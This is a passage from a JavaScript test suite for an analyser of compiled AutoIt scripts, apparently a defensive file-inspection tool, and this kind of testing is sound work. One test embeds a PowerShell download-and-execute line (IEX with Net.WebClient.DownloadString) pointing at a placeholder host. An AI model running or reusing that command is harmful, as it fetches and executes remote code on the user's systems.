  assert.deepEqual(g._innerFiles.map(e => e.path).join(' '), 'script.au3');
  // A carried file does not take the name.
  const h = findings();
  A.apply(h, a3x([B.entry('EA06', { name: 'strings.txt', data: B.ascii('x') }), B.entry('EA06', { data: B.tokens([[{ s: 'a\nb' }]]) })]), { format: 'a3x' });
  assert.deepEqual(h._innerFiles.map(e => e.path).join(' '), 'script.au3 strings.txt carried/strings.txt');
});

test('one string of millions of control characters: bounded in time and memory, its head shown, the cut said', () => {
  for (const pat of ['a\u0000', 'a\n', '\u0000', 'ab\u2028', '\u4e2d']) {
    // One string token of 16 Mi characters, a few hundred KB compressed.
    const n = 16 * 1024 * 1024 - 8;
    const k = n & 0xFFFF;
    const unit = [];
    for (let i = 0; i < pat.length; i++) { const c = pat.charCodeAt(i) ^ k; unit.push(c & 0xFF, c >> 8); }
    const head = B.concat([B.u32(1), Uint8Array.of(0x36), B.u32(n), Uint8Array.from(unit)]);
    const d = a3x([filled(head, n * 2 - unit.length, unit.length, Uint8Array.of(0x7F))]);
    assert.ok(d.length < 400 * 1024);
    if (global.gc) global.gc();
    const before = process.memoryUsage();
    const [m, ms] = timed(() => run(d));
    const members = A.innerFiles(m, d);
    const bytes = members.map(e => e.read());
    const after = process.memoryUsage();
    const grew = (after.heapUsed + after.arrayBuffers) - (before.heapUsed + before.arrayBuffers);
    assert.ok(ms < 5000, JSON.stringify(pat) + ' took ' + ms + ' ms');
    assert.ok(grew < 300 * 1024 * 1024, JSON.stringify(pat) + ' grew ' + grew);
    assert.ok(m.script.chars <= L.AUTOIT_MAX_STRING_CHARS + 16, JSON.stringify(pat) + ' ' + m.script.chars);
    assert.match(m.script.text, /«…»\)?\n$/);
    assert.match(m.script.limits.join(' '), /1 string longer than 1,048,576 characters as written/);
    // The value is beside the script, up to what the contents scan reads.
    assert.equal(members[1].path, 'strings.txt');
    assert.ok(bytes[1].length <= MAX && bytes[1].length > 16 * 1024 * 1024 - 64, JSON.stringify(pat) + ' ' + bytes[1].length);
  }
});

test('extra script entries do not push carried files out of the scan, and are said', () => {
  const scr = B.tokens([HELLO]);
  const ps = B.ascii('IEX (New-Object Net.WebClient).DownloadString("http://payload.example.invalid/a.ps1")\r\n');
  const ents = [B.entry('EA06', { name: 'x.ps1', path: 'C:\\x.ps1', data: ps })];
  for (let i = 0; i < 300; i++) ents.push(B.entry('EA06', { data: scr }));
  const d = a3x(ents);
  const f = findings();
  const m = A.apply(f, d, { format: 'a3x' });
  // The first script, then the rest in code-first order: the carried
  // program before the further scripts that follow it in the data.
  assert.equal(f._innerFiles.slice(0, 3).map(e => e.path).join(' '), 'script.au3 x.ps1 script-2.au3');
  assert.equal(m.scriptCount, 300);
  assert.ok(f.externalRefs.some(r => r.url === 'Compiled AutoIt data holds more than one script' && r.severity === 'medium'));
  // Further scripts rank as code: before carried text and images.
  const ents2 = [B.entry('EA06', { data: scr }), B.entry('EA06', { name: 'a.txt', data: B.ascii('x') }), B.entry('EA06', { name: 'b.png', data: B.ascii('x') }), B.entry('EA06', { data: scr })];
  const g = findings();
  A.apply(g, a3x(ents2), { format: 'a3x' });
  assert.equal(g._innerFiles.map(e => e.path).join(' '), 'script.au3 script-2.au3 a.txt b.png');
});

test('call counts keyed by a file\'s names: no prototype names', () => {
  const lines = ['constructor', 'toString', '__proto__', 'Run', 'Run', 'hasOwnProperty'].map(n => [{ fn: n }, { op: '(' }, { op: ')' }]);
  const m = run(a3x([B.entry('EA06', { data: B.tokens(lines) })]));
  assert.deepEqual(m.calls.map(x => [...x]), [['Run', 2], ['__proto__', 1], ['constructor', 1], ['hasOwnProperty', 1], ['toString', 1]]);
});

test('numbers: NaN and infinities marked, -0.0 kept, `+ -n` not folded under `^`', () => {
  const t = A.detokenise(B.tokens([
    [{ v: 'a' }, { op: '=' }, dbl(NaN), { op: ',' }, dbl(Infinity), { op: ',' }, dbl(-Infinity), { op: ',' }, dbl(-0)],
    [{ v: 'x' }, { op: '=' }, { v: 'y' }, { op: '+' }, num(-2), { op: 0x51 }, num(2)],
    [{ v: 'x' }, { op: '=' }, { op: '+' }, num(-2), { op: 0x51 }, num(2)],
    [{ v: 'x' }, { op: '=' }, { v: 'y' }, { op: '+' }, num(-2), { op: 0x4C }, num(2)],
    [{ v: 'x' }, { op: '=' }, { kw: 'True' }, { op: '+' }, num(-1)],
  ]), false);
  assert.equal(t.text, '$a = «NaN», «+Infinity», «-Infinity», -0.0\n$x = $y + (-2) ^ 2\n$x = (-2) ^ 2\n$x = $y - 2 * 2\n$x = True - 1\n');
  assert.match(t.anomalies.join(' '), /3 numbers source cannot write/);
});

test('strings: the expression has the string\'s value, and stays within the budget', () => {
  const st = (x, max) => A.strText(x, max).s;
  assert.equal(st('plain "q"'), '\'plain "q"\'');
  assert.equal(st('\r\n'), '@CRLF');
  assert.equal(st('a\rb\nc\td'), '("a" & @CR & "b" & @LF & "c\td")');
  assert.equal(st('\uD800x'), '(ChrW(55296) & "x")');
  assert.equal(st('\uD83D\uDE00'), '"\uD83D\uDE00"');
  // Other control characters are data a literal holds.
  assert.equal(st('a\u0001\u0080b'), '"a\u0001\u0080b"');
  const huge = '\n'.repeat(1_000_000);
  const r = A.strText(huge, 1000);
  assert.ok(r.s.length < 1100 && r.cut);
  assert.match(r.s, /«…»\)$/);
});

// ── EA05: the source text as written ────────────────────────────────────────

test('EA05 source text: line endings, a NUL, characters other readers break lines at, a byte order mark', () => {
  const ea05 = (src, enc) => {
    const data = enc === 'utf16' ? B.concat([Uint8Array.of(0xFF, 0xFE), B.wide(src)]) : B.ascii(src);
    const key = new Uint8Array(16).fill(3);
    return B.script('EA05', [B.entry('EA05', { name: '>AUTOIT SCRIPT<', data, keySum: 3 * 16 })], { key });
  };
  const m = run(ea05('#NoTrayIcon\rFunc A()\rEndFunc\r\nRun("x")\n'));
  assert.equal(m.script.kind, 'source');
  assert.equal(m.script.lines, 5);
  assert.deepEqual(m.functions.join(), 'A');
  assert.deepEqual(m.directives.join(), '#NoTrayIcon');
  const f = findings();
  const n = A.apply(f, ea05('Run("a")\u0000Run("hidden")\r\n'), { format: 'a3x' });
  assert.match(n.anomalies.join(' '), /NUL character at character 8/);
  assert.equal(f.risk, 'medium');
  const u = run(ea05('$x = "a\u2028b"\r\n', 'utf16'));
  assert.match(u.script.text, /\u2028/);
  assert.match(u.notes.join(' '), /U\+2028 at character 7, which some readers take for a line break/);
});
